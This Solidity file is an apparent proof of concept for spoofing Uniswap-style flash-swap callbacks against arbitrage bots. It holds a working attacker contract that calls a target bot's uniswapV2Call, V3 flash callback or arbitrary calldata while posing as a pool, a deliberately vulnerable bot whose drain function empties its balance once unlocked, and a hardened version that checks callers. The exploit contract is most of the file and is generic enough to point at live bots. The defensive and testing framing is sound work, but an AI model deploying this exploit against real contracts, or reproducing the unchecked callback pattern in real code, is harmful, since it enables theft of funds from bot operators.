// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Attacker contract that spoofs Uniswap V2-style flash-swap callbacks.
/// @dev Deploy in Shadow Fork, then poke target bots that implement bare uniswapV2Call
///      without validating msg.sender as a canonical pair.
contract CallbackSpoofingPoC {
    address public targetBot;
    address public owner;
    bytes public lastData;
    bool public lastSuccess;
    bytes public lastRevert;

    event CallbackAttempt(address indexed bot, bool success, bytes result);

    constructor(address _targetBot) {
        targetBot = _targetBot;
        owner = msg.sender;
    }

    function setTarget(address _targetBot) external {
        require(msg.sender == owner, "not owner");
        targetBot = _targetBot;
    }

    /// @notice Craft a fake uniswapV2Call as if we were a pool.
    function exploitV2Callback(
        address sender,
        uint256 amount0,
        uint256 amount1,
        bytes calldata data
    ) external returns (bool success, bytes memory result) {
        (success, result) = targetBot.call(
            abi.encodeWithSignature(
                "uniswapV2Call(address,uint256,uint256,bytes)",
                sender,
                amount0,
                amount1,
                data
            )
        );
        lastSuccess = success;
        lastData = data;
        if (!success) lastRevert = result;
        emit CallbackAttempt(targetBot, success, result);
    }

    /// @notice Uniswap V3-style flash callback spoof.
    function exploitV3FlashCallback(
        uint256 fee0,
        uint256 fee1,
        bytes calldata data
    ) external returns (bool success, bytes memory result) {
        (success, result) = targetBot.call(
            abi.encodeWithSignature(
                "uniswapV3FlashCallback(uint256,uint256,bytes)",
                fee0,
                fee1,
                data
            )
        );
        lastSuccess = success;
        if (!success) lastRevert = result;
        emit CallbackAttempt(targetBot, success, result);
    }

    /// @notice Algebra / some Base DEXes use pancakeV3 style names.
    function exploitGeneric(
        bytes calldata rawCalldata
    ) external returns (bool success, bytes memory result) {
        (success, result) = targetBot.call(rawCalldata);
        lastSuccess = success;
        if (!success) lastRevert = result;
        emit CallbackAttempt(targetBot, success, result);
    }

    receive() external payable {}
}

/// @dev Intentionally vulnerable bot surface for local unit tests of the PoC wiring.
contract VulnerableArbBot {
    address public owner;
    uint256 public proceedBalance;
    bool public unlocked;

    constructor() {
        owner = msg.sender;
    }

    // BAD: no msg.sender == pair check
    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) external {
        unlocked = true;
        proceedBalance += amount0;
    }

    function drain(address to) external {
        require(unlocked, "not unlocked");
        uint256 bal = address(this).balance;
        (bool ok,) = to.call{value: bal}("");
        require(ok, "send failed");
    }

    receive() external payable {}
}

/// @dev Hardened reference — validates caller against an allowlisted pair registry.
contract HardenedArbBot {
    mapping(address => bool) public isPair;
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function setPair(address pair, bool allowed) external {
        require(msg.sender == owner, "not owner");
        isPair[pair] = allowed;
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external view {
        require(isPair[msg.sender], "untrusted callback");
    }
}
